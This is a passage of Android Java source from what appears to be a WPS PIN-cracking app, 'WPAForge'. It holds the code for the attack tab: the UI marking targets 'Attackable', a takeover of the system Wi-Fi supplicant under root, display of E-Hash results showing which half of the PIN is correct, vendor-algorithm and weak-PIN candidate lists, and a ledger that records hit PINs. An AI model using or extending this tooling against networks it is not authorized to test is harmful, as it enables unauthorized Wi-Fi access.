            bg = hit ? AmberTheme.OK_BG : (dead ? AmberTheme.DANGER_SOFT_BG
                    : AmberTheme.WARN_BG);
            edge = dead ? AmberTheme.EDGE_DANGER : AmberTheme.EDGE;
            wpsVerdictLine.setText(head);
            wpsVerdictLine.setTextColor(hit ? OK_GREEN : (dead ? DANGER : AmberTheme.WARN));
            wpsVerdictWhy.setText(why);
            wpsVerdictCard.setBackground(roundBgStroked(
                    bg, edge, AmberTheme.RADIUS_CARD, 0.9f));
            return;
        } else if (t == null) {
            head = L.s("先选一个目标", "Pick a target first");
            why = L.s("点「扫描」找附近的 WPS 网络，再点「选择」挑一个。",
                    "Tap Scan for nearby WPS networks, then Pick one.");
            bg = AmberTheme.CARD_2;
            edge = AmberTheme.EDGE;
        } else if (plan != null && !plan.runnable) {
            head = L.s("这个目标打不了", "Cannot attack this target");
            why = plan.headline(zh);
            bg = AmberTheme.DANGER_SOFT_BG;
            edge = AmberTheme.EDGE_DANGER;
        } else {
            head = L.s("可以打 · " + (plan == null ? 0 : plan.totalCount) + " 次",
                    "Attackable · " + (plan == null ? 0 : plan.totalCount) + " tries");
            String a = io.github.wlmosv_png.wpaforge.wps.WpsPlan.humanDuration(
                    plan == null ? 0 : plan.fastSeconds(), zh);
            String b = io.github.wlmosv_png.wpaforge.wps.WpsPlan.humanDuration(
                    plan == null ? 0 : plan.slowSeconds(), zh);
            why = L.s(a + " ~ " + b + " · 按下面的顺序自动试，命中就停",
                    a + " ~ " + b + " · runs the steps below, stops on a hit");
            bg = AmberTheme.OK_BG;
            edge = AmberTheme.EDGE;
        }

        wpsVerdictLine.setText(head);
        wpsVerdictLine.setTextColor(running ? ACCENT
                : (t != null && plan != null && !plan.runnable) ? DANGER : TEXT);
        wpsVerdictWhy.setText(why);
        wpsVerdictCard.setBackground(roundBgStroked(
                bg, edge, AmberTheme.RADIUS_CARD, 0.9f));
    }

    /**
     * 引擎状态压成一行（1.9.106）。
     *
     * <p>接管模式是**必需**的：系统 supplicant 把 WPS_CANCEL / DISCONNECT / SCAN
     * 全裁掉了，logcat 里 0 条 WPS 协议日志 —— 不接管就永远看不到协议事实。
     * 所以它不该是一个要用户理解的开关，而是「开始时会自动做、并提前说清会断网」。
     *
     * <p>只有两种情况下出现按钮：上次没恢复完（残留标记）、上次失败。
     */
    private void renderWpsEngineLine() {
        if (wpsEngineLine == null) return;
        final boolean zh = zhUi();
        final io.github.wlmosv_png.wpaforge.wps.WpsNative.State st =
                io.github.wlmosv_png.wpaforge.wps.WpsNative.state();
        String s;
        int color;
        boolean needRestore = false;

        if (st.phase == io.github.wlmosv_png.wpaforge.wps.WpsNative.Phase.ACTIVE) {
            s = L.s("接管中 · 本机已断网，结束后自动恢复", "takeover active - offline until it ends");
            color = ACCENT;
        } else if (st.phase == io.github.wlmosv_png.wpaforge.wps.WpsNative.Phase.PREPARING) {
            s = L.s("准备中（正在暂停系统 Wi-Fi）", "preparing (pausing system Wi-Fi)");
            color = AmberTheme.WARN;
        } else if (st.phase == io.github.wlmosv_png.wpaforge.wps.WpsNative.Phase.RESTORING) {
            s = L.s("正在恢复网络…", "restoring network…");
            color = AmberTheme.WARN;
        } else if (st.phase == io.github.wlmosv_png.wpaforge.wps.WpsNative.Phase.FAILED) {
            s = L.s("上次接管失败：" + (st.lastError == null || st.lastError.isEmpty()
                    ? "原因未知" : st.lastError), "last takeover failed: " + st.lastError);
            color = DANGER;
            needRestore = true;
        } else if (io.github.wlmosv_png.wpaforge.wps.WpsNative.hasPendingRestore(this)) {
            s = L.s("检测到上次没恢复完 —— 点下面「恢复网络」",
                    "previous run did not restore - tap Restore network");
            color = DANGER;
            needRestore = true;
        } else if (!io.github.wlmosv_png.wpaforge.wps.WpsNative.abiSupported()
                || !io.github.wlmosv_png.wpaforge.wps.WpsBundled.ready(this)) {
            s = L.s("引擎受限：自带 supplicant 不可用（需 arm64 + 资源就绪）——"
                            + "只能用系统 supplicant，而它的 WPS 命令被裁剪，基本跑不通",
                    "bundled engine unavailable (needs arm64 + assets) - the system "
                            + "supplicant has its WPS commands trimmed, so this will not work");
            color = DANGER;
        } else {
            s = L.s("引擎：自带 supplicant（开始时会接管 Wi-Fi 约几十秒，结束自动恢复）",
                    "engine: bundled supplicant (takes over Wi-Fi during the run, "
                            + "restored afterwards)");
            color = AmberTheme.TEXT_FAINT;
        }
        wpsEngineLine.setText(s);
        wpsEngineLine.setTextColor(color);
        if (wpsTakeoverRestoreBtn != null) {
            wpsTakeoverRestoreBtn.setVisibility(needRestore ? View.VISIBLE : View.GONE);
        }
    }

    /**
     * 渲染协议卡（1.9.106 接线）。
     *
     * <p>这是「能不能打」最硬的证据，比任何文案都可信：
     * M2D 是否收到、E-Hash1/2 校验结果、EAP 是否失败。
     */
    private void renderWpsProtoCard(String verdict, int hash1, int hash2,
                                    boolean sawM2d, boolean sawAfter,
                                    boolean failed, int failMsg, int failCfg) {
        if (wpsProtoView == null) return;
        final boolean zh = zhUi();

        StringBuilder sb = new StringBuilder();
        sb.append(two(zh ? "M2D" : "M2D",
                sawM2d ? (zh ? "收到" : "got") : (zh ? "未收到" : "none")));
        sb.append('\n').append(two(zh ? "M3+" : "M3+",
                sawAfter ? (zh ? "进入正式交换" : "exchange") : (zh ? "未进入" : "none")));
        if (hash1 != 0) {
            sb.append('\n').append(two("E-Hash1", hash1 > 0
                    ? (zh ? "通过 → 前 4 位正确" : "match (prefix OK)")
                    : (zh ? "不匹配 → 前 4 位错误" : "mismatch (prefix wrong)")));
        }
        if (hash2 != 0) {
            sb.append('\n').append(two("E-Hash2", hash2 > 0
                    ? (zh ? "通过 → 后 3 位正确" : "match (suffix OK)")
                    : (zh ? "不匹配 → 后 3 位错误" : "mismatch (suffix wrong)")));
        }
        if (failed) {
            /* 真实日志里存在这种组合：E-Hash1 通过（前 4 位对）、E-Hash2 未过、
             * AP 回 WPS-FAIL config_error=18。只写「前 4 位正确」会让人以为有进展。 */
            String f = (failMsg >= 0 || failCfg >= 0)
                    ? (zh ? "（msg=" + failMsg + " config_error=" + failCfg + "）"
                          : " (msg=" + failMsg + " config_error=" + failCfg + ")")
                    : "";
            /* 两种「失败」必须分开说：有 E-Hash 才叫 PIN 被判错；
             * 没有 E-Hash 说明 AP 在 M2D 就中止、PIN 从没被校验过。 */
            final boolean pinChecked = hash1 != 0 || hash2 != 0;
            sb.append('\n').append(two(zh ? "本次" : "this try",
                    pinChecked
                            ? (zh ? "整条 PIN 被 AP 判错" + f : "PIN rejected" + f)
                            : (zh ? "会话被 AP 中止（PIN 未被校验）" + f
                                  : "session aborted by AP (PIN never checked)" + f)));
        }
        if (verdict != null && !verdict.isEmpty()) {
            String text;
            try {
                text = io.github.wlmosv_png.wpaforge.wps.WpsProtoLog.verdictText(
                        io.github.wlmosv_png.wpaforge.wps.WpsProtoLog.Verdict
                                .valueOf(verdict), zh);
            } catch (Throwable t) {
                text = verdict;
            }
            sb.append('\n').append(two(zh ? "结论" : "verdict", text));
        }
        if (sb.length() == 0) {
            sb.append(L.s("等待任务…（接管模式下这里会显示真实协议交互）",
                    "waiting… (real protocol exchange shows up here)"));
        }
        wpsProtoView.setText(sb.toString());

        if (wpsProtoBadge != null) {
            boolean ok = "PREFIX_OK".equals(verdict) || "SUCCESS".equals(verdict)
                    || "PIN_OK".equals(verdict);
            boolean bad = "ABORT_AFTER_M2D".equals(verdict) || "AP_LOCKED".equals(verdict)
                    || "PREFIX_WRONG".equals(verdict) || "NO_M2D".equals(verdict);
            wpsProtoBadge.setText(ok ? L.s("有进展", "progress")
                    : bad ? L.s("有结论", "concluded")
                          : L.s("进行中", "running"));
            wpsProtoBadge.setTextColor(ok ? OK_GREEN : bad ? AmberTheme.WARN
                    : AmberTheme.TEXT_DIM);
        }
    }

    /** 等宽两列：{@code 左标签  右值}。 */
    private static String two(String k, String v) {
        StringBuilder sb = new StringBuilder(k);
        while (sb.length() < 10) sb.append(' ');
        return sb.append(v).toString();
    }

    /** 日志筛选：切换最低级别（全部 \/ 关键 \/ 问题）。 */
    private void setWpsLogLevel(io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level lv) {
        wpsLogMin = lv;
        styleWpsLogFilter();
        refreshWpsLogView();
    }

    /** 日志筛选胶囊的选中态（三档互斥）。 */
    private void styleWpsLogFilter() {
        styleWpsChip(wpsLogChipKey,
                wpsLogMin == io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level.INFO);
        styleWpsChip(wpsLogChipIssue,
                wpsLogMin == io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level.WARN);
        styleWpsChip(wpsLogChipAll,
                wpsLogMin == io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level.DEBUG);
    }

    private void styleWpsChip(TextView t, boolean on) {
        if (t == null) return;
        t.setTextColor(on ? ACCENT : AmberTheme.TEXT_DIM);
        t.setBackground(roundBg(on ? AmberTheme.ACCENT_BG : AmberTheme.CARD_2,
                AmberTheme.RADIUS_CHIP));
    }

    /** 折叠 / 展开日志。 */
    private void toggleWpsLog() {
        wpsLogOpen = !wpsLogOpen;
        if (wpsLogCard != null) {
            wpsLogCard.setVisibility(wpsLogOpen ? View.VISIBLE : View.GONE);
        }
        if (wpsLogScroll != null) {
            wpsLogScroll.setVisibility(wpsLogOpen ? View.VISIBLE : View.GONE);
        }
        if (wpsLogChevron != null) {
            wpsLogChevron.setImageDrawable(new io.github.wlmosv_png.wpaforge.ui.StatusIcons(
                    wpsLogOpen ? io.github.wlmosv_png.wpaforge.ui.StatusIcons.Kind.CHEVRON_DOWN
                               : io.github.wlmosv_png.wpaforge.ui.StatusIcons.Kind.CHEVRON_RIGHT,
                    ACCENT));
        }
        if (wpsLogOpen) refreshWpsLogView();
    }

    /** 级别 → 颜色（日志正文按级别上色）。 */
    private static int wpsLogColor(io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level lv) {
        switch (lv) {
            case DEBUG:
                return AmberTheme.TERM_DIM;
            case OK:
                return OK_GREEN;
            case WARN:
                return AmberTheme.WARN;
            case ERR:
                return AmberTheme.DANGER;
            case INFO:
            default:
                return AmberTheme.TERM_FG;
        }
    }

    /**
     * 刷新日志视图（1.9.106：按**级别**筛选与上色）。
     *
     * <p>旧版按行内容做子串匹配（{@code line.contains("[结论]")}）来「猜」重要性 ——
     * 改一句提示语筛选就静默失效，且没有任何测试会发现。
     * 现在级别是条目上的字段（{@code WpsLogManager.Level}），
     * 筛选与颜色都读它，与文案无关。
     */
    private void refreshWpsLogView() {
        if (wpsLogView == null) return;
        java.util.List<io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Entry> list =
                wpsLogMgr.entries(wpsLogMin);
        android.text.SpannableStringBuilder sb = new android.text.SpannableStringBuilder();
        for (io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Entry e : list) {
            int start = sb.length();
            sb.append(e.line());
            sb.setSpan(new android.text.style.ForegroundColorSpan(wpsLogColor(e.level)),
                    start, sb.length(), android.text.Spanned.SPAN_EXCLUSIVE_EXCLUSIVE);
            sb.append('\n');
        }
        if (sb.length() == 0) {
            sb.append(L.s("[*] 这一档暂时没有日志\n", "[*] nothing at this level yet\n"));
        }
        wpsLogView.setText(sb);
        if (wpsLogCount != null) {
            int all = wpsLogMgr.count(io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level.DEBUG);
            int issues = wpsLogMgr.count(io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level.WARN);
            wpsLogCount.setText(wpsLogMin == io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level.DEBUG
                    ? String.valueOf(all)
                    : list.size() + "/" + all
                      + (issues > 0 ? " · " + L.s("问题 " + issues, "issues " + issues) : ""));
            wpsLogCount.setTextColor(issues > 0 ? AmberTheme.WARN : AmberTheme.TEXT_FAINT);
        }
        if (wpsLogScroll != null && wpsLogOpen) {
            wpsLogScroll.post(() -> wpsLogScroll.fullScroll(View.FOCUS_DOWN));
        }
    }

    /**
     * WPS 页初始状态：尚未扫描。
     *
     * <p>必须在页面上说清「现在什么都没做」—— 否则空列表会被误解成
     * 「附近没有 WPS 网络」，而实际是「还没开始找」。
     * 这两种状态在用户眼里完全不同（前者是结论，后者是未开始）。
     */

    /**
     * 兜底：强制恢复网络（1.9.103）。
     *
     * <p>三种情况会用到：上次进程被杀、接管中崩溃、或用户提前想恢复。
     * 它只做「开 Wi-Fi + 杀残留 supplicant」，不依赖任何任务状态。
     */
    private void onForceRestoreNetwork() {
        wpsLog(L.s("[接管] 手动恢复网络…", "[takeover] manual restore…"));
        new Thread(() -> {
            try {
                io.github.wlmosv_png.wpaforge.wps.WpsNative.stop(this);
            } catch (Throwable ignored) {
            }
            runOnUiThread(() -> {
                boolean pending = io.github.wlmosv_png.wpaforge.wps.WpsNative
                        .hasPendingRestore(this);
                Toast.makeText(this, pending
                                ? L.s("恢复未完成，请再点一次（或检查 Wi-Fi 开关）",
                                      "restore incomplete - tap again or check the Wi-Fi switch")
                                : L.s("已恢复网络", "network restored"),
                        Toast.LENGTH_LONG).show();
                renderWpsEngineLine();
                runWpsEnvCheck();
            });
        }, "wps-restore").start();
    }

    private void showWpsNotScanned() {
        if (wpsScanStatus != null) {
            wpsScanStatus.setText(L.s(
                    "尚未扫描。点右上角「扫描」查找附近的 WPS 网络。",
                    "Not scanned yet. Tap Scan at the top right to look for nearby WPS networks."));
            wpsScanStatus.setVisibility(View.VISIBLE);
        }
        if (wpsScanBar != null) wpsScanBar.setVisibility(View.GONE);
    }

    /**
     * WPS 运行环境检查（2026-12-03）。
     *
     * <p>三项：Root / supplicant 控制口存在 / 控制口能回话。
     * 只做只读探测（发一条 STATUS），不改变任何 Wi-Fi 状态。
     * 失败时不弹窗打断用户，只把原因写进日志区 —— 用户点「开始」时
     * 仍会由 RootProber 的通道自检再拦一次。
     */
    private void runWpsEnvCheck() {
        new Thread(() -> {
            try {
                /* 2026-12-03 真机修复（OnePlus PJX110 / Android 15）：
                 * 原实现在 **App 进程**里直接调 WpsHelper.resolveSock()，
                 * 而 supplicant socket 目录是 770 wifi:wifi，
                 * App 是 u0_a290，既非 root 也不在 wifi 组 → 必然读不到。
                 * 真机表现：环境检查报「找不到 supplicant 控制口」，
                 * 但同一条命令在 root 下跑是 CHANNEL_OK / COMPLETED。
                 *
                 * 现在改为在 **root helper 进程**里探测（probeEnv），
                 * App 只解析 helper 输出 —— 这才是 WPS 实际执行时用的通道。 */
                io.github.wlmosv_png.wpaforge.wps.WpsController.EnvProbe probe =
                        io.github.wlmosv_png.wpaforge.wps.WpsController
                                .probeEnv(getApplicationContext());
                final boolean fRoot = probe.rootOk;
                final String fSock = probe.sockPath;
                final boolean fReply = probe.socketReplies;
                final String fDiag = probe.diag;
                runOnUiThread(() -> {
                    try {
                        io.github.wlmosv_png.wpaforge.wps.WpsEnvCheck.Result r =
                                io.github.wlmosv_png.wpaforge.wps.WpsEnvCheck.judge(
                                        fRoot, fSock, fReply, fDiag,
                                        android.os.Build.VERSION.RELEASE,
                                        android.os.Build.VERSION.SDK_INT);
                        for (String line : io.github.wlmosv_png.wpaforge.wps.WpsEnvCheck
                                .checklist(fRoot, fSock, fReply)) {
                            wpsLog("  " + line);
                        }
                        if (r.ok) {
                            wpsLog(L.s("[环境] " + r.title, "[env] " + r.title));
                        } else {
                            wpsLog(L.s("[环境] " + r.title, "[env] " + r.title));
                            wpsLog("  " + r.detail.replace("\n", "\n  "));
                        }
                        /* 1.9.102：把「supplicant 命令能力」也报出来。
                         *
                         * 真机实测本机 supplicant 被厂商裁剪：只有
                         * STATUS / WPS_PIN / BSS / SIGNAL_POLL 可用，
                         * WPS_CANCEL / DISCONNECT / SCAN 全回 "UNKNOWN COMMAND"。
                         * 不说清这件事，用户会觉得「点了没反应 = 软件坏了」；
                         * 而它实际影响的是「失败后无法立即清理 WPS 状态」。
                         *
                         * 探测是安全的：只发 WPS_CANCEL（取消自己的状态），
                         * 不接触任何 AP。 */
                        new Thread(() -> {
                            final Boolean canCancel =
                                    io.github.wlmosv_png.wpaforge.wps.WpsController
                                            .probeCancelSupport(getApplicationContext());
                            if (canCancel == null) return;
                            runOnUiThread(() -> {
                                if (canCancel) {
                                    wpsLog(L.s("[环境] supplicant 支持 WPS_CANCEL（可在失败后清理状态）",
                                            "[env] supplicant supports WPS_CANCEL"));
                                } else {
                                    wpsLog(L.s("[环境] 本机 supplicant 不支持 WPS_CANCEL"
                                                    + "（厂商裁剪）：失败后无法立即清理 WPS 状态，"
                                                    + "连跑时可能遇到「WPS 忙」，程序会自动等待重试",
                                            "[env] this supplicant has no WPS_CANCEL "
                                                    + "(OEM-trimmed): state cannot be cleared after "
                                                    + "a failed try, so back-to-back runs may hit "
                                                    + "\"WPS busy\" — the app waits and retries"));
                                }
                            });
                        }, "wps-cancel-probe").start();
                    } catch (Throwable ignored) {
                    }
                });
            } catch (Throwable ignored) {
            }
        }, "wps-env-check").start();
    }
    /* 1.9.106：这里只剩「候选从哪来」的三档。
     * 拆半（原第 4 档）已从产品移除 —— 本机读不到前后两轮可比的协议日志，
     * 且上万次尝试 × 8~30 秒 = 一天以上，现实中不可用。 */
    private static final String[] WPS_MODE_ZH = {
            "厂商算法（BSSID 派生）", "内置弱 PIN 表", "我的列表（导入）"};
    private static final String[] WPS_MODE_EN = {
            "Vendor algorithms", "Built-in weak PINs", "My list (imported)"};

    /* ---- 接管模式（1.9.103）---- */
    /** 用户是否启用了接管模式（持久化，见 Prefs）。 */
    private boolean wpsTakeoverEnabled = false;
    /** 本轮是否真的接管过（用于 finally 决定要不要恢复网络）。 */
    private volatile boolean wpsTakeoverUsed = false;
    /** early-fail 的原因（WpsProtoLog.Verdict 名；空 = 没有）。 */
    private volatile String wpsProtoAbort = "";

    // ---------------- 第二阶段：台账 ----------------

    /** 开一个新任务并落台账（新任务不覆盖旧任务）。 */
    private void wpsTaskStart(String bssid, String ssid, int mode) {
        long now = System.currentTimeMillis();
        wpsTaskId = io.github.wlmosv_png.wpaforge.wps.WpsLedger.newTaskId(bssid, now);
        wpsTask = io.github.wlmosv_png.wpaforge.wps.WpsLedger.start(wpsTaskId, bssid, ssid, mode, now);
        boolean zh = L.s("a", "b").equals("a");
        // 结构化：任务创建 —— 任务 ID / 目标身份 / 策略
        wpsLog(L.s("[任务] 创建 " + wpsTaskId, "[task] created " + wpsTaskId));
        wpsLog(L.s("[目标] SSID=" + (ssid == null || ssid.isEmpty() ? "(未知)" : ssid)
                        + "  BSSID=" + bssid,
                "[target] SSID=" + (ssid == null || ssid.isEmpty() ? "(unknown)" : ssid)
                        + "  BSSID=" + bssid));
        /* 1.9.106：执行已改为「按计划走」，wpsMode 不再决定跑什么，
         * 所以这里不再打「策略=厂商算法」这种会误导人的一行 ——
         * 真正要跑什么由紧随其后的 [计划] 日志说明。 */
        // 绑定到任务管理器（断点归属校验用；换目标后不会串进度）
        wpsTaskMgr().bind(wpsTaskId, bssid, ssid, mode, now);
        if (!wpsLedger().upsert(wpsTask)) {
            wpsLog(L.s("[!] 台账写入失败（历史记录可能不完整）", "[!] ledger write failed"));
        }
    }

    /** 把当前进度/最近一条结果同步进台账。 */
    private void wpsTaskSync(String lastPin, String lastResult) {
        if (wpsTask == null) return;
        try {
            wpsTask.updatedAtMs = System.currentTimeMillis();
            wpsTask.doneCount = wpsSession == null ? wpsTask.doneCount : wpsSession.tried;
            if (lastPin != null && !lastPin.isEmpty()) wpsTask.lastPin = lastPin;
            if (lastResult != null && !lastResult.isEmpty()) wpsTask.lastResult = lastResult;
            wpsLedger().upsert(wpsTask);
        } catch (Throwable t) {
            wpsLog("[err] 台账更新: " + t);
        }
    }

    /** 结束当前任务（写状态与终止原因）；命中证据一并落账。 */
    private void wpsTaskFinish(String status, String reason) {
        if (wpsTask == null) return;
        try {
            wpsTask.status = status;
            wpsTask.endReason = reason == null ? "" : reason;
            wpsTask.endedAtMs = System.currentTimeMillis();
            wpsTask.updatedAtMs = wpsTask.endedAtMs;
            if (wpsSession != null) {
                wpsTask.doneCount = wpsSession.tried;
                if (wpsSession.hitPin != null && !wpsSession.hitPin.isEmpty()) {
                    wpsTask.hitPin = wpsSession.hitPin;
                    wpsTask.hitVerdict = wpsSession.hitVerdict;
                    wpsTask.evidence = io.github.wlmosv_png.wpaforge.wps.WpsEngine.evidenceSummary(wpsSession);
                    wpsTask.hitOnline = wpsSession.hitOnline;
                    wpsTask.connVerify = wpsSession.hitOnline
                            ? "ONLINE" : L.s("已连上但当时没拿到 IP", "connected, no IP yet");
                }
                // 纠错结果落账（P0-3）：原始判定/PIN 与修正判定同时保留；
                // 应用重启后从台账读回，不会退回「命中」。
                if (wpsSession.hitCorrected) {
                    wpsTask.corrected = true;
                    wpsTask.originalVerdict = wpsSession.hitOriginalVerdict;
                    wpsTask.originalPin = wpsSession.hitOriginalPin;
                    wpsTask.correctedVerdict = wpsSession.hitCorrectedVerdict;
                    wpsTask.correctionReason = wpsSession.hitCorrectionReason;
                    wpsTask.correctedAtMs = wpsSession.hitCorrectedAtMs;
                    // 纠错后当前有效判定是 NOT_TARGET → 不保留为"命中"
                    wpsTask.hitPin = "";
                    wpsTask.hitVerdict = wpsSession.hitVerdict;
                    wpsTask.evidence = io.github.wlmosv_png.wpaforge.wps.WpsEngine.correctionSummary(wpsSession);
                }
            }
            wpsLedger().upsert(wpsTask);
        } catch (Throwable t) {
            wpsLog("[err] 台账收尾: " + t);
        }
    }

    private LinearLayout wpsImportRow;
    private static final int REQ_WPS_IMPORT = 0x7A51;
    /** 「选择材料文件」的 SAF 请求码（离线校验用）。 */
    private static final int REQ_OFFLINE_PICK = 0x7A62;

    private void refreshWpsImportLine() {
        if (wpsImportLine == null) return;
        int n = io.github.wlmosv_png.wpaforge.wps.WpsDataManager.count(getFilesDir());
        wpsImportLine.setText(L.s("我的列表：", "My list: ") + n
                + L.s(" 条（策略切到「我的列表」时使用）",
                      " entries (used by the 'My list' strategy)"));
    }

    /**
     * 粘贴导入：先解析并**预览结果**（有效 / 无效 / 重复 / 每种无效原因），
     * 用户确认后才真正保存。修复前是静默保存 —— 8 位非法校验位被悄悄改写、
     * 长数字串被悄悄丢尾，用户无从知道导入结果对不对。
     */
    private void showWpsPasteDialog() {
        final EditText input = new EditText(this);
        input.setInputType(android.text.InputType.TYPE_CLASS_TEXT
                | android.text.InputType.TYPE_TEXT_FLAG_MULTI_LINE);
        input.setMinLines(6);
        input.setHint(L.s("每行一个 PIN（7 位或 8 位）。8 位但不合法会原样保留并提示，不会悄悄改。",
                "One PIN per line (7 or 8 digits). Invalid 8-digit values are kept as-is with a note."));
        final TextView prev = new TextView(this);
        prev.setTextSize(AmberTheme.FS_SMALL);
        prev.setTextColor(AmberTheme.TEXT_DIM);
        prev.setPadding(px(4), px(6), px(4), px(4));
        prev.setText(L.s("（输入后点下方「预览」查看解析结果；「保存」把有效候选追加保存）",
                "(press Preview below; Save appends valid candidates)"));
        // 预览按钮嵌在 view 内 —— AlertDialog 的按钮一碰就关框，
        // 预览要看解析明细，必须在框里完成。
        final Button prevBtn = btnSecondary(L.s("预览解析结果", "Preview"));
        prevBtn.setEnabled(false);
        android.text.TextWatcher tw = new android.text.TextWatcher() {
            public void beforeTextChanged(CharSequence s, int a, int b, int c) { }
            public void onTextChanged(CharSequence s, int a, int b, int c) { }
            public void afterTextChanged(android.text.Editable e) {
                boolean has = e != null && e.length() > 0;
                prevBtn.setEnabled(has);
                if (!has) prev.setText(L.s("（无输入）", "(empty)"));
            }
        };
        input.addTextChangedListener(tw);
        prevBtn.setOnClickListener(v -> {
            String text = input.getText() == null ? "" : input.getText().toString();
            io.github.wlmosv_png.wpaforge.wps.WpsCandidates.Report rep =
                    io.github.wlmosv_png.wpaforge.wps.WpsDataManager.parse(text);
            io.github.wlmosv_png.wpaforge.wps.WpsDataManager.ImportSummary isum =
                    io.github.wlmosv_png.wpaforge.wps.WpsDataManager
                            .summarize(rep, L.s("a", "b").equals("a"));
            StringBuilder sb = new StringBuilder();
            sb.append(L.s("原始输入：", "Raw: ")).append(text.length())
                    .append(L.s(" 字符  有效候选：", " chars | valid: "))
                    .append(rep.accepted.size())
                    .append(L.s("  无效：", " | invalid: ")).append(rep.invalidCount)
                    .append(L.s("  重复：", " | dup: "))
                    .append(Math.max(0, rep.accepted.size() - new java.util.LinkedHashSet<>(
                            rep.accepted).size())).append("\n");
            if (rep.truncated) sb.append(L.s("（输入超限已截断）\n", "(input truncated)\n"));
            if (!rep.issues.isEmpty()) {
                sb.append(L.s("\n错误明细（位置 / 原因）：\n", "\nIssues (pos / reason):\n"));
                int shown = Math.min(rep.issues.size(), 8);
                for (int i = 0; i < shown; i++) {
                    io.github.wlmosv_png.wpaforge.wps.WpsCandidates.Issue it = rep.issues.get(i);
                    sb.append("  #").append(it.pos).append(' ').append(it.reason).append("\n");
                }
                if (rep.issues.size() > shown) sb.append(L.s(
                        "  …还有 " + (rep.issues.size() - shown) + " 条\n",
                        "  …and " + (rep.issues.size() - shown) + " more\n"));
            } else {
                sb.append(L.s("\n无错误：全部可导入。", "\nNo errors: all importable."));
            }
            prev.setText(sb.toString());
        });
        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.addView(input);
        box.addView(prevBtn, topGap(6));
        box.addView(prev);
        io.github.wlmosv_png.wpaforge.ui.NetDialog pasteDlg = new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                L.s("粘贴 PIN 列表（解析后确认）", "Paste PIN list (preview first)"), null);
        pasteDlg.addView(box);
        pasteDlg.setPositive(L.s("保存", "Save"), nd ->
                wpsImportCommit(input.getText() == null ? "" : input.getText().toString(), true));
        pasteDlg.setNegative(L.s("取消", "Cancel"), null);
        pasteDlg.show();
    }

    /** 预览确认后真正写入。 */
    private void wpsImportCommit(String text, boolean append) {
        int n = io.github.wlmosv_png.wpaforge.wps.WpsDataManager
                .save(getFilesDir(), text == null ? "" : text, append);
        refreshWpsImportLine();
        Toast.makeText(this, L.s("已保存，共 " + n + " 条",
                "Saved, " + n + " total"), Toast.LENGTH_SHORT).show();
    }

    private void pickWpsFile() {
        try {
            android.content.Intent i = new android.content.Intent(
                    android.content.Intent.ACTION_OPEN_DOCUMENT);
            i.addCategory(android.content.Intent.CATEGORY_OPENABLE);
            i.setType("*/*");
            startActivityForResult(i, REQ_WPS_IMPORT);
        } catch (Throwable t) {
            Toast.makeText(this, "无法打开文件选择器: " + t.getMessage(),
                    Toast.LENGTH_LONG).show();
        }
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, android.content.Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        // 离线校验的材料导入走独立通道，必须先分流 ——
        // 否则会被下面 WPS 的守卫直接 return 掉，表现为「点了没反应」。
        if (requestCode == REQ_OFFLINE_PICK) {
            handleOfflinePick(resultCode, data);
            return;
        }
        if (requestCode != REQ_WPS_IMPORT || resultCode != RESULT_OK || data == null) return;
        final android.net.Uri uri = data.getData();
        if (uri == null) return;
        new Thread(() -> {
            String text = null;
            java.io.InputStream in = null;
            try {
                in = getContentResolver().openInputStream(uri);
                java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream();
                byte[] buf = new byte[8192];
                int n;
                while ((n = in.read(buf)) > 0) bos.write(buf, 0, n);
                text = new String(bos.toByteArray(), java.nio.charset.StandardCharsets.UTF_8);
            } catch (Throwable t) {
                final String msg = String.valueOf(t);
                runOnUiThread(() -> Toast.makeText(this, "读取失败: " + msg,
                        Toast.LENGTH_LONG).show());
                return;
            } finally {
                if (in != null) try {
                    in.close();
                } catch (Throwable ignored) {
                }
            }
            final String ft = text;
            runOnUiThread(() -> {
                int n = io.github.wlmosv_png.wpaforge.wps.WpsCandidates
                        .saveCustom(getFilesDir(), ft, true);
                refreshWpsImportLine();
                Toast.makeText(this, L.s("已导入，共 " + n + " 条",
                        "Imported, " + n + " total"), Toast.LENGTH_LONG).show();
            });
        }, "wps-import").start();
    }

    /** WpsPlan 的步骤类型 → 候选来源编号（0 厂商 / 1 弱 PIN / 2 自定义）。 */
    private static int wpsModeOfPlanKind(String kind) {
        if ("CUSTOM".equals(kind)) return 2;
        if ("VENDOR".equals(kind)) return 0;
        return 1;
    }

    private void wpsLog(String line) {
        // 2026-11-09 架构升级：日志格式/缓冲/裁剪统一由 WpsLogManager 负责
        //（时间戳、有界缓冲、并发安全都在那边，可离线单测）。
        wpsLogMgr.log(line);
        /* 1.9.102：同时写一份到 logcat。
         *
         * WPS 日志原来**只存在内存里**（界面 TextView），既不落盘也不进系统日志，
         * 于是用户报「WPS 点了没反应」时没有任何可取证的东西 —— 只能靠复述。
         * 这里补一条只读埋点（tag WPAForgeWPS），用 logcat 就能完整取出。
         */
        try {
            android.util.Log.i("WPAForgeWPS", line);
        } catch (Throwable ignored) { }
        // 1.9.106：日志视图按**级别**筛选与上色，不再整段重画
        //（WPS 页可能尚未构建 —— onResume 早于 buildWpsTab，此时只入缓冲）
        if (wpsLogView != null) {
            runOnUiThread(this::refreshWpsLogView);
        }
    }

    /** 显式级别的日志（结论 / 失败 / 进展用这个，界面按级别上色）。 */
    private void wpsLogAt(io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level lv, String line) {
        wpsLogMgr.log(lv, "", line);
        try {
            android.util.Log.i("WPAForgeWPS", line);
        } catch (Throwable ignored) {
        }
        if (wpsLogView != null) runOnUiThread(this::refreshWpsLogView);
    }

    /** 扫描进度：转圈 + 一行阶段文字（不再干等三十秒后突然蹦出来）。 */
    private void wpsScanBusy(boolean on, String text) {
        if (wpsScanBar != null) wpsScanBar.setVisibility(on ? View.VISIBLE : View.GONE);
        if (wpsScanStatus == null) return;
        if (on && text != null && !text.isEmpty()) {
